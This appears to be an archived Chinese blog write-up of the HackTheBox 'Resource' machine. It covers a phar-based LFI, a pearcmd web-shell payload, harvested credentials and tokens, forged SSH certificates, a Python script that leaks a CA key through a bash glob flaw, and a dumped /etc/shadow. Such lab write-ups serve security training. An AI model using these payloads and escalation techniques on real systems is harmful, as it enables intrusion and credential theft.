---
title: Machine - Resource
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2025/01/machine-resource
published_at: '2025-01-07'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- HackTheBox
summary: Z3n1th blog
license: 版权归原作者所有
content_hash: sha256:dbf371cd4d5d2f18a9002110d56a0cc68b16b6f6ffcb5011737d8a19e1d7fb72
---

> **原文标题**：Machine - Resource
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2025/01/machine-resource>
> **发布日期**：2025-01-07 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Resource

## 0x1 nmap

```bash
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.2p1 Debian 2+deb12u3 (protocol 2.0)
| ssh-hostkey:
|   256 d5:4f:62:39:7b:d2:22:f0:a8:8a:d9:90:35:60:56:88 (ECDSA)
|_  256 fb:67:b0:60:52:f2:12:7e:6c:13:fb:75:f2:bb:1a:ca (ED25519)
80/tcp   open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://itrc.ssg.htb/
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
2222/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 f2:a6:83:b9:90:6b:6c:54:32:22:ec:af:17:04:bd:16 (ECDSA)
|_  256 0c:c3:9c:10:f5:7f:d3:e4:a8:28:6a:51:ad:1a:e1:bf (ED25519)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.94SVN%E=4%D=8/4%OT=22%CT=1%CU=35224%PV=Y%DS=2%DC=T%G=Y%TM=66AF0
OS:1D4%P=x86_64-pc-linux-gnu)SEQ(SP=108%GCD=1%ISR=10D%TI=Z%CI=Z%II=I%TS=A)O
OS:PS(O1=M53AST11NW7%O2=M53AST11NW7%O3=M53ANNT11NW7%O4=M53AST11NW7%O5=M53AS
OS:T11NW7%O6=M53AST11)WIN(W1=FE88%W2=FE88%W3=FE88%W4=FE88%W5=FE88%W6=FE88)E
OS:CN(R=Y%DF=Y%T=3F%W=FAF0%O=M53ANNSNW7%CC=Y%Q=)T1(R=Y%DF=Y%T=3F%S=O%A=S+%F
OS:=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=3F%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5
OS:(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z
OS:%F=R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(R=Y%DF=
OS:N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=40%
OS:CD=S)

Uptime guess: 36.120 days (since Sat Jun 29 09:28:18 2024)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=264 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 143/tcp)
HOP RTT       ADDRESS
1   490.33 ms 10.10.16.1
2   221.31 ms 10.129.23.43
```

给了个域名加入到 `/etc/hosts`

## 0x2 Web-80

![image.png](./images/01.webp)

```
SSH IT资源中心是一个集中式的集线器，可以毫不费力地满足您的所有IT需求。我们的资源中心是解决网站问题、管理SSH访问、解决病毒清除和解决各种安全问题的权威一站式服务。我们致力于提供全渠道解决方案，我们的内部专家在战略上定位于利用他们的专业知识，确保我们整个组织的无缝和安全的数字体验。您的方便和安心是我们的首要任务，我们期待着在我们充满活力的企业中将每一个IT挑战转化为增长和提高效率的机会
```

进行子域名爆破发现有一个域名 `signserv.ssg.htb`

```bash
└─$ ffuf -u "http://10.129.21.28" -H "HOST: FUZZ.ssg.htb" -w /usr/share/wordlists/n0kovo_subdomains/n0kovo_subdomains_huge.txt -t 200 -mc all -fc 302

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://10.129.21.28
 :: Wordlist         : FUZZ: /usr/share/wordlists/n0kovo_subdomains/n0kovo_subdomains_huge.txt
 :: Header           : Host: FUZZ.ssg.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 200
 :: Matcher          : Response status: all
 :: Filter           : Response status: 302
________________________________________________

signserv                [Status: 404, Size: 22, Words: 2, Lines: 1, Duration: 297ms]
```

我们在浏览器中访问时,它会响应 `404 {"detail":"Not Found"}` 。因此再次 `FUZZ` 一次(这次结果就很快了)

```bash
└─$ ffuf -u "http://signserv.ssg.htb/FUZZ" -w /usr/share/wordlists/SecLists/Discovery/Web-Content/raft-medium-directories.txt -t 100

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://signserv.ssg.htb/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/SecLists/Discovery/Web-Content/raft-medium-directories.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 100
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

docs                    [Status: 200, Size: 939, Words: 150, Lines: 31, Duration: 276ms]
```

![image.png](./images/02.webp)

访问后发现是 `FastAPI`,它是一个现代、快速（高性能）的 `Web` 框架，用于基于标准 `Python` 类型提示使用 `Python` 构建 `API`。这显示了一个 `FastAPI` 接口,公开了用于在 `/v1/sign` 处签名证书的端点。文档显示它接受 `POST` 请求并包含 `HTTPValidationError`、 `KeyRequest` 和 `ValidationError` 的架构。该端点可能处理证书签名操作,并且存在的请求和响应结构。
进行目录爆破发现有一个 `api` 接口(是没有权限访问的)

![image.png](./images/03.webp)

然后发现了创造的 `ticket` 的 `id` 都是从 9 开始的于是尝试过爆破但是也是都失败了看来是没有权限

![image.png](./images/04.webp)

跳转页面都是用 `page` 接口进行使用,于是就尝试使用这个去使用 `LFI`,先 `FUZZ` 一下看看有没有什么好用的参数

```bash
└─$ ffuf -u "http://itrc.ssg.htb/?page=FUZZ" -w /usr/share/wordlists/SecLists/Discovery/Web-Content/raft-medium-directories.txt -fs 3120 -recursion

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://itrc.ssg.htb/?page=FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/SecLists/Discovery/Web-Content/raft-medium-directories.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 3120
________________________________________________

admin         [Status: 200, Size: 1331, Words: 136, Lines: 26, Duration: 434ms]
login         [Status: 200, Size: 2709, Words: 239, Lines: 44, Duration: 1084ms]
register      [Status: 200, Size: 2842, Words: 255, Lines: 45, Duration: 1084ms]
logout        [Status: 200, Size: 2627, Words: 196, Lines: 39, Duration: 1297ms]
db            [Status: 200, Size: 2276, Words: 158, Lines: 35, Duration: 1295ms]
index         [Status: 200, Size: 2276, Words: 158, Lines: 35, Duration: 432ms]
dashboard     [Status: 200, Size: 1331, Words: 136, Lines: 26, Duration: 226ms]
ticket        [Status: 200, Size: 1331, Words: 136, Lines: 26, Duration: 241ms]
```

然后发现 `db` 的页面被删了,于是到 `admin` 的页面查看,得到了一个 `zzinter` 的用户

![image.png](./images/05.webp)

在该页面有两个功能,第一个是可以 `ping` 一个 `IP` 或者 `Host`

![image.png](./images/06.webp)

第二个是可以增加一个 `AD` 的用户

![image.png](./images/07.webp)

可以查看关闭的 `tickets`

![image.png](./images/08.webp)

然后在创造 `tickets` 的上传压缩包中,当我使用空压缩包上传时会返回一些报错(也能看到路径)

![image.png](./images/09.webp)

这里调用 `ZipArchive::open()` 方法来打开上传的 `ZIP` 文件,服务器处理 `ZIP` 文件的内容。错误表明：如果 `ZIP` 文件为空或无效, `ZipArchive::open()` 会抛出不推荐使用的警告。如果无法访问 `ZIP` 存档中的文件, `hash_file()` 会生成警告。
发现 `page` 参数可控首先想到了 `LFI`,又知道路径于是先查看一下 `create_ticket.php` 文件,但是这里直接用 `http://itrc.ssg.htb/?page=/var/www/itrc/api/create_ticket.php` 是不行的,因为服务器似乎只能访问没有后缀的 php 文件,所以最后的 payload 如下
`http://itrc.ssg.htb/?page=/var/www/itrc/api/create_ticket`

![image.png](./images/10.webp)

报错表明脚本 `/var/www/itrc/api/create_ticket.php` 尝试使用第 3 行的 `session_start()`启动会话，但会话已处于活动状态。想尝试发现源码好像没什么方法,于是还是把重心回到 `create_ticket` 的压缩包上,一开始尝试在压缩包里面放一个用于反弹 `shell` 的恶意 `php` 脚本但是发现不解析接受不到 `shell`,尝试软连接也不能生效,发现我们对要上传的 `zip` 文件可控

而且刚才通过报错发现使用 `ZipArchive` 类来处理 `ZIP` 文件,这里可以 `LFI` 就可以尝试使用一个有意思的协议 `phar`,于是可以进行 `phar` 反系列化攻击,全部看下来也是有关联,在一个 `PHP` 框架的上传一个压缩包,关于 `phar` 协议与 `phar` 反序列化的可以看看这篇

<https://pankas.top/2022/04/28/phar%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E5%AD%A6%E4%B9%A0%E7%AC%94%E8%AE%B0/>

于是就把 `payload` 处换成 `?page=phar://uploads/xxx.zip/x`,前面的 xxx 的压缩包名字可以在 `ticket` 里面点击压缩包的图标就能看到链接,分析后查看是自己压缩包名字的 `sha1` 值,最后的 x 在这里是压缩包里面恶意 `php` 文件的名字,于是这样子就可以拿到 `shell`

其实这里还有另一个非预期(听国外老哥说用 tp 的漏洞去 RCE),先用 `Nessus` 扫描发现 `thinkphp` 的指纹然后用 `pearcmd` 写文件(`pearcmd` 文件包含),链接如下我就不写具体解法了

<https://github.com/Mr-xn/thinkphp_lang_RCE?tab=readme-ov-file>

改里面的 `payload`

```
GET /index.php?page=../../../../../../../../usr/local/lib/php/pearcmd&+config-create+/&/<?system($_GET['cmd']);?>+/var/www/itrc/uploads/shell.php
```

更详细可以看 4xura 的, <https://4xura.com/ctf/htb/htb-writeup-resource>

![image.png](./images/11.webp)

![image.png](./images/12.webp)

## 0x3 Shell as www-data

在该用户的家目录下没有发现 `flag`,发现了其他两个用户 `zzinter` 和 `msainristil`,然后在刚进去的目录发现了一个 `db.php`(一开始 `FUZZ` 有发现这个端点看来在 `web` 端被删掉了)

```bash
www-data@itrc:/var/www/itrc$ cat db.php
cat db.php
<?php

$dsn = "mysql:host=db;dbname=resourcecenter;";
$dbusername = "jj";
$dbpassword = "ugEG5rR5SG8uPd";
$pdo = new PDO($dsn, $dbusername, $dbpassword);

try {
    $pdo->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
} catch (PDOException $e) {
    die("Connection failed: " . $e->getMessage());
```

但是这里的账号密码无法用 `mysql` 进行登录(`rabbit hole`)
在 web 端我们看到有一个包含 ZIP 文件的 `/uploads` 路径,其中可能包括来自 Web 应用程序的附加 ZIP 文件。我们可以使用 `zipgrep` 来枚举敏感数据。由于我的目标是寻找有关用户 `zzinter` 和 `msainristil` 的信息作为我们的下一个横向目标，因此我们 payload 如下

```bash
www-data@itrc:/var/www/itrc$ for zipfile in uploads/*.zip; do zipgrep "msainristil" "$zipfile"; done
<ds/*.zip; do zipgrep "msainristil" "$zipfile"; done
itrc.ssg.htb.har:            "text": "user=msainristil&pass=82yards2closeit",
itrc.ssg.htb.har:                "value": "msainristil"
msainristil:82yards2closeit
```

## 0x4 Shell as msainristil

得到账号密码就进行 ssh 登录

![image.png](./images/13.webp)

在该用户的家目录下发现有 `decommission_old_ca` 文件夹,里面有一个 RSA 密钥对，它是一个 CA 私钥,可以通过 `decomission ITRC SSH Certificate` 封闭票证上传

![image.png](./images/14.webp)

CA 私钥是证书颁发机构用来签署数字证书的高度安全的密钥。这些证书验证实体（如用户、服务器或应用程序）的身份并在网络内建立信任,详细资料可以看看这篇

<https://dmuth.medium.com/ssh-at-scale-cas-and-principals-b27edca3a5d>

CA 私钥 `ca-itrc` 可以对其他公钥进行签名,从而创建系统信任的证书。它与普通 SSH 私钥不同,普通 SSH 私钥充当 SSH 基础设施中的可信凭据,允许对 SSH 凭证进行无缝且可扩展的管理。 `ca-itrc.pub` 是命令 `ssh-keygen -y -f ca-itrc` 的结果

![image.png](./images/15.webp)

于是我们可以使用 CA 私钥对公钥进行签名,创建并指定证书对其有效的用户为 `zzinter` 进行登录
先生成一个新的 RSA 密钥对,然后进行签名

```bash
ssh-keygen -t rsa -b 2048 -f zzzkey
ssh-keygen -s ca-itrc -I ca-itrc.pub -n zzinter zzzkey.pub

ssh-keygen -Lf zzzkey-cert.pub(检查该证书)
msainristil@itrc:~/decommission_old_ca$ ssh-keygen -Lf zzzkey-cert.pub
zzzkey-cert.pub:
        Type: [email protected] user certificate
        Public key: RSA-CERT SHA256:9mpmVOch3Zx3oVKxj0p8ywK+iLf2Eh8i5JxsbMHiBoY
        Signing CA: RSA SHA256:BFu3V/qG+Kyg33kg3b4R/hbArfZiJZRmddDeF2fUmgs (using rsa-sha2-512)
        Key ID: "ca-itrc.pub"
        Serial: 0
        Valid: forever
        Principals:
                zzinter
        Critical Options: (none)
        Extensions:
                permit-X11-forwarding
                permit-agent-forwarding
                permit-port-forwarding
                permit-pty
                permit-user-rc
```

可以使用此签名密钥对以 zzinter 身份进行 SSH 登录(记得把密钥的权限改成 600 不然会报错)

```bash
chmod 600 zzzkey-cert.pub
ssh -o CertificateFile=zzzkey-cert.pub -i zzzkey zzinter@localhost
```

![image.png](./images/16.webp)

![image.png](./images/17.webp)

## 0x5 Shell as zzinter

![image.png](./images/18.webp)

切换到该用户的家目录就可以拿到 user 了,查看了一下开放的端口又跑了一下 `linpeas` 发现没有看到任何端口 2222 打开,这和一开始 `nmap` 收集到的信息也不大符合,发现这个就是在一个 `docker` 里,我们实际上正在连接到 `127.223.0.3`，而 `0.0.0.0:22` 仍处于 `LISTEN` 状态

```bash
zzinter@itrc:~$ netstat -ano
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       Timer
tcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN      off (0.00/0/0)
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      off (0.00/0/0)
tcp        0      0 127.0.0.11:43883        0.0.0.0:*               LISTEN      off (0.00/0/0)
tcp        1      0 172.223.0.3:80          172.223.0.1:41490       CLOSE_WAIT  keepalive (4849.10/0/0)
tcp        0    304 172.223.0.3:22          10.10.16.26:50066       ESTABLISHED on (0.34/0/0)
tcp        0      0 127.0.0.1:22            127.0.0.1:43212         ESTABLISHED keepalive (6845.61/0/0)
tcp        0      0 127.0.0.1:43212         127.0.0.1:22            ESTABLISHED keepalive (6845.60/0/0)
tcp        0      0 172.223.0.3:53960       10.10.16.26:9999        ESTABLISHED off (0.00/0/0)
tcp6       0      0 :::22                   :::*                    LISTEN      off (0.00/0/0)
udp        0      0 127.0.0.11:51915        0.0.0.0:*                           off (0.00/0/0)
Active UNIX domain sockets (servers and established)
Proto RefCnt Flags       Type       State         I-Node   Path
unix  2      [ ]         STREAM     CONNECTED     291848
unix  3      [ ]         STREAM     CONNECTED     286325
unix  3      [ ]         STREAM     CONNECTED     286326
unix  2      [ ]         STREAM     CONNECTED     286301
unix  3      [ ]         STREAM     CONNECTED     291206
unix  3      [ ]         STREAM     CONNECTED     291205
```

在家目录发现有一个 sh 文件(root 权限)

```bash
zzinter@itrc:~$ cat sign_key_api.sh
#!/bin/bash

usage () {
    echo "Usage: $0 <public_key_file> <username> <principal>"
    exit 1
}

if [ "$#" -ne 3 ]; then
    usage
fi

public_key_file="$1"
username="$2"
principal_str="$3"

supported_principals="webserver,analytics,support,security"
IFS=',' read -ra principal <<< "$principal_str"
for word in "${principal[@]}"; do
    if ! echo "$supported_principals" | grep -qw "$word"; then
        echo "Error: '$word' is not a supported principal."
        echo "Choose from:"
        echo "    webserver - external web servers - webadmin user"
        echo "    analytics - analytics team databases - analytics user"
        echo "    support - IT support server - support user"
        echo "    security - SOC servers - support user"
        echo
        usage
    fi
done

if [ ! -f "$public_key_file" ]; then
    echo "Error: Public key file '$public_key_file' not found."
    usage
fi

public_key=$(cat $public_key_file)

curl -s signserv.ssg.htb/v1/sign -d '{"pubkey": "'"$public_key"'", "username": "'"$username"'", "principals": "'"$principal"'"}' -H "Content-Type: application/json" -H "Authorization:Bearer 7Tqx6owMLtnt6oeR2ORbWmOPk30z4ZH901kH6UUT6vNziNqGrYgmSve5jCmnPJDE"
```

此 shell 脚本旨在使用 `signserv.ssg.htb` 上的 Web 服务对具有特定主体的 SSH 公钥进行签名,在 SSH 中,主体是指允许使用 SSH 证书进行身份验证的用户或主机身份。当证书颁发机构 (CA) 签署公钥时,它可以指定该证书对其有效的一个或多个主体。这些主体列在证书中,并由 SSH 服务器检查以确定该证书是否已被给定用户或主机授权。

然后这里的脚本其实也是和 `http://signserv.ssg.htb/docs` 这个文档对应了,由于我们通过上面的 shell 脚本获得了主体和令牌，因此我们可以轻松地在本地创建 RSA 密钥对并通过 API `/v1/sign` 对其进行签名(这一步也和之前类似)。有了生成的 key 和 key.pub ，然后将 `key.pub` 的内容复制到 curl 命令中，这将输出一个签名的公钥，我们可以将其保存为 `key-cert.pub`

```bash
ssh-keygen -t rsa -b 2048 -f key && chmod 600 key

curl -X 'POST' \
  'http://signserv.ssg.htb/v1/sign' \
  -H 'accept: text/plain' \
  -H 'Content-Type: application/json' \
  -H "Authorization:Bearer 7Tqx6owMLtnt6oeR2ORbWmOPk30z4ZH901kH6UUT6vNziNqGrYgmSve5jCmnPJDE" \
  -d '{
  "pubkey": "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCXimIZd21H+0PH3UUP9D9bfa9aUbKdWfiQMnDFFDJQMt+j5XqhBHyw1qqYUBvf4ri9XR/s1+qgHkdKB2TaxNEOtYbBguC5in0therO1lhk5f2E6wdwZIi0PrzMhoCoxrV2I+JSVJkz8rBF8cwsJKoqklKz/hXmc6qzpJfzuajqkVE60UofP8sFv8jTzuAMloXmVlsKMjVRevvrnnxi/9nwwZ1GTmyCZVOJ553mA4ZthvdqBhf0rJyW91qulCAWDfiejPbPEL6K+S3BIezkUH5YIE8g7+6GQZzixLy7jNNhmiCMfftynFxYIaUR7O7MDjBSjREuiGoZsj3kn245wl+N zzinter@itrc",
  "principals": "support",
  "username": "support"
}' \
> key-cert.pub
```

![image.png](./images/19.webp)

根据脚本发现里面的用户的介绍中使用 `support` 用户可以对服务进行修改和起作用,可以尝试使用私钥 key 登录另一个 SSH 端口 2222(这个主机是 ssg)

```bash
ssh -o CertificateFile=key-cert.pub -i key [email protected] -p 2222
```

但是会发现会报错是并未解析到 `ssg.htb`

![image.png](./images/20.webp)

于是发现我们可以回到 `msainristil` 用户然后伪造 `root` 用户(方法和上面差不多)

```bash
msainristil@itrc:~/decommission_old_ca$ ssh-keygen -t rsa -b 2048 -f rkey
msainristil@itrc:~/decommission_old_ca$ ssh-keygen -s ca-itrc -I ca-itrc.pub -n root rkey.pub
Signed user key rkey-cert.pub: id "ca-itrc.pub" serial 0 for root valid forever
msainristil@itrc:~/decommission_old_ca$ chmod 600 rkey.pub
msainristil@itrc:~/decommission_old_ca$ ssh -o CertificateFile=rkey.pub -i rkey root@localhost
msainristil@itrc:~/decommission_old_ca$ ssh -o CertificateFile=rkey-cert.pub -i rkey root@localhost
Linux itrc 5.15.0-117-generic #127-Ubuntu SMP Fri Jul 5 20:13:28 UTC 2024 x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Thu Jul 25 12:49:07 2024 from 10.10.14.23
root@itrc:~#whoami
root
```

于是进行修改`/etc/hosts` 后进行 ssh 连接

![image.png](./images/21.webp)

## 0x6 Shell as support

![image.png](./images/22.webp)

我们可以进入 `/etc/ssh/auth_principals` 目录,该目录与 `OpenSSH` 的证书颁发机构（CA）功能结合使用。它包含以用户帐户命名的文件,每个文件都列出了允许以该用户身份进行身份验证的主体(或身份),每个文件对应一个用户并列出有效的主体。当用户尝试使用 SSH 证书进行身份验证时,服务器会检查证书主体是否与 `/etc/ssh/auth_principals` 中相应文件中列出的任何主体相匹配。

![image.png](./images/23.webp)

输出告诉我们，用户 zzinter 可以使用 `zzinter_temp` 的 SSH 证书进行身份验证，root 可以使用 `support` 和 `root_user` 的 SSH 证书进行身份验证,这说明在创建和签署 SSH 证书时,我们需要指定主体与用户名匹配。我们可以再次使用 `FastAPI` 使用新的 RSA 密钥对来签署证书。使用脚本形式运行以前的进程(省的手敲)

```bash
#!/bin/bash

# Generate SSH key pair
ssh-keygen -t rsa -b 2048 -f key -N "" && chmod 600 key

# Extract the public key
PUB_KEY=$(cat key.pub)

# Make the API call to sign the key
curl -X 'POST' \
  'http://signserv.ssg.htb/v1/sign' \
  -H 'accept: text/plain' \
  -H 'Content-Type: application/json' \
  -H "Authorization:Bearer 7Tqx6owMLtnt6oeR2ORbWmOPk30z4ZH901kH6UUT6vNziNqGrYgmSve5jCmnPJDE" \
  -d "{
  \"pubkey\": \"$PUB_KEY\",
  \"principals\": \"zzinter_temp\",
  \"username\": \"zzinter\"
}" \
> key-cert.pub && \
chmod 600 key-cert.pub

# Log in with cert
ssh -o CertificateFile=key-cert.pub -i key [email protected] -p 2222
```

运行此脚本,我们可以 `zzinter` 用户身份通过​​ SSH 登录 ssg 机器

## 0x7 Shell as zzinter in ssg

![image.png](./images/24.webp)

看得出 `/opt/sign_key.sh` 是提权的关键,查看一下这个文件

```bash
#!/bin/bash

usage () {
    echo "Usage: $0 <ca_file> <public_key_file> <username> <principal> <serial>"
    exit 1
}

if [ "$#" -ne 5 ]; then
    usage
fi

ca_file="$1"
public_key_file="$2"
username="$3"
principal="$4"
serial="$5"

if [ ! -f "$ca_file" ]; then
    echo "Error: CA file '$ca_file' not found."
    usage
fi

if [[ $ca == "/etc/ssh/ca-it" ]]; then
    echo "Error: Use API for signing with this CA."
    usage
fi

itca=$(cat /etc/ssh/ca-it)
ca=$(cat "$ca_file")
if [[ $itca == $ca ]]; then
    echo "Error: Use API for signing with this CA."
    usage
fi

if [ ! -f "$public_key_file" ]; then
    echo "Error: Public key file '$public_key_file' not found."
    usage
fi

supported_principals="webserver,analytics,support,security"
IFS=',' read -ra principal <<< "$principal_str"
for word in "${principal[@]}"; do
    if ! echo "$supported_principals" | grep -qw "$word"; then
        echo "Error: '$word' is not a supported principal."
        echo "Choose from:"
        echo "    webserver - external web servers - webadmin user"
        echo "    analytics - analytics team databases - analytics user"
        echo "    support - IT support server - support user"
        echo "    security - SOC servers - support user"
        echo
        usage
    fi
done

if ! [[ $serial =~ ^[0-9]+$ ]]; then
    echo "Error: '$serial' is not a number."
    usage
fi

ssh-keygen -s "$ca_file" -z "$serial" -I "$username" -V -1w:forever -n "$principals" "$public_key_name"
```

这个具有 `sudo` 权限的脚本允许我们使用 CA 签署公钥,在一开始的枚举中，我发现只有 root 用户才能访问 `/etc/ssh/ca-it` 和其他 CA 密钥。但现在我们可以使用 sudo 命令访问它们,示例的 payload 应该如下

```bash
ssh-keygen -s "$ca_file" -z "$serial" -I "$username" -V -1w:forever -n "$principals" "$public_key_name"
```

但是如果我们想使用 ca-it 密钥通过 SUDO 脚本对 RSA 进行签名,系统会告诉我们改用 `signserv Web` 应用程序上的 API。但如果我们去 API 为用户 root 签名密钥，那么 API 会响应管理员用户禁止。所以我们可以尝试在本地找到一个有效的 CA 密钥来为 root 用户和相应的主体进行签名

首先可以在自行生成 RSA 密钥对

```bash
ssh-keygen -t rsa -b 2048 -f key
sudo /opt/sign_key.sh "some-ca-key" key.pub root root_user 1
```

BASH 脚本在充当设计程序的角色时往往容易受到攻击。我们可以对某些代码使用各种替换。例如，通配符 `*` 表示任意字符的占位符。该脚本存在 `Bash Globbing` 漏洞。它旨在通过比较我们提供的 CA 和 `/etc/ssh` 目录中的原始 CA 来阻止我们使用 `cat-it` 密钥。因此，我们可以通过尝试 base64字符(RSA 密钥的格式)来 `leak` 原始密钥,并在末尾添加通配符 `*` ,脚本如下(多等待一会就行)

```python
import subprocess

# SSH key elements
header = "-----BEGIN OPENSSH PRIVATE KEY-----"
footer = "-----END OPENSSH PRIVATE KEY-----"
ba64chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/="
key = []
line= 0

# Iterates over each character to test if it's the next correct one
while True:
    for char in ba64chars:
    	# Constructs a test key with *
        testKey = f"{header}\n{''.join(key)}{char}*"
        with open("ca-test", "w") as f:
            f.write(testKey)
        proc = subprocess.run(
            ["sudo", "/opt/sign_key.sh", "ca-test", "key.pub", "root", "root_user", "1"],
            capture_output=True
        )

        # If matched, Error code 1
        if proc.returncode == 1:
            key.append(char)
            # Adds a newline every 70 characters
            if len(key) > 1 and (len(key) - line) % 70 == 0:
                key.append("\n")
                line += 1
            break
    else:
        break

# Constructs the final SSH key from the discovered characters
caKey = f"{header}\n{''.join(key)}\n{footer}"
print("The final leaked ca-it is: ", caKey)
with open("ca-it", "w") as f:
    f.write(caKey)
```

![image.png](./images/25.webp)

随着 `ca-it` 泄露(记得改权限),我们可以使用它为用户 root 及其我们之前创建的的相应主体 `root_user` 签署新生成的密钥对(这里是 rootkey)

```bash
ssh-keygen -t rsa -b 2048 -f rootkey
ssh-keygen -s ca-it -z 1234 -I root -V -100w:forever -n root_user rootkey.pub
ssh -o CertificateFile=rootkey-cert.pub -i rootkey root@localhost -p 2222
```

![image.png](./images/26.webp)

还有一个非预期的 `CAP_MKNOD` 提权也可以看 4xura 的 wp

## 0x8 Shell as root

![image.png](./images/27.webp)

Hashes

```bash
root@ssg:~# cat /etc/shadow
root:$y$j9T$qpGVMzY3EEEN7mc8vCa/r0$vyQQ/Jnzax8ldwJp6CLYh3q95Mg0kOmmJUXS4zXL.p0:19779:0:99999:7:::
daemon:*:19579:0:99999:7:::
bin:*:19579:0:99999:7:::
sys:*:19579:0:99999:7:::
sync:*:19579:0:99999:7:::
games:*:19579:0:99999:7:::
man:*:19579:0:99999:7:::
lp:*:19579:0:99999:7:::
mail:*:19579:0:99999:7:::
news:*:19579:0:99999:7:::
uucp:*:19579:0:99999:7:::
proxy:*:19579:0:99999:7:::
www-data:*:19579:0:99999:7:::
backup:*:19579:0:99999:7:::
list:*:19579:0:99999:7:::
irc:*:19579:0:99999:7:::
gnats:*:19579:0:99999:7:::
nobody:*:19579:0:99999:7:::
_apt:*:19579:0:99999:7:::
systemd-network:*:19579:0:99999:7:::
systemd-resolve:*:19579:0:99999:7:::
messagebus:*:19579:0:99999:7:::
systemd-timesync:*:19579:0:99999:7:::
pollinate:*:19579:0:99999:7:::
sshd:*:19579:0:99999:7:::
syslog:*:19579:0:99999:7:::
uuidd:*:19579:0:99999:7:::
tcpdump:*:19579:0:99999:7:::
tss:*:19579:0:99999:7:::
landscape:*:19579:0:99999:7:::
fwupd-refresh:*:19579:0:99999:7:::
usbmux:*:19760:0:99999:7:::
support:$6$6PVrerMoSFiInKtK$ygS.t0QznetnEX6ISXSrqdoCVALfJSqVmzZHgb5.5NvNu3lMZtLEK4euiUYZ.9Z5pOXj1RNRXSimzPQKpJF8j0:19760:0:99999:7:::
lxd:!:19760::::::
zzinter:$y$j9T$QZtFGv4zay5fhCo2.GIj0/$6yL9hvVakB27NMsfAbQpOvDgqeZj2w4dAMnpZQS9zID:19779:0:99999:7:::
_laurel:!:19928::::::
```
